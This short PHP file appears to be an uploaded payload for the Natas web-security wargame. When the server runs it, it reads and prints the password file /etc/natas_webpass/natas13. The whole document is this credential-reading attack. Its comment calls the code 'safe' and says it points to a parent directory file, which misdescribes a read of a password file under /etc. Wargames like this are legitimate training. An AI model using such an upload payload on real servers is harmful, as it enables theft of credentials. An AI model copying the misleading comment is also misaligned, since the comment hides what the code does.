<?php
// Safely points to the parent directory file
$filePath = '/etc/natas_webpass/natas13';

if (file_exists($filePath)) {
    readfile($filePath);
} else {
    echo "File not found.";
}
?>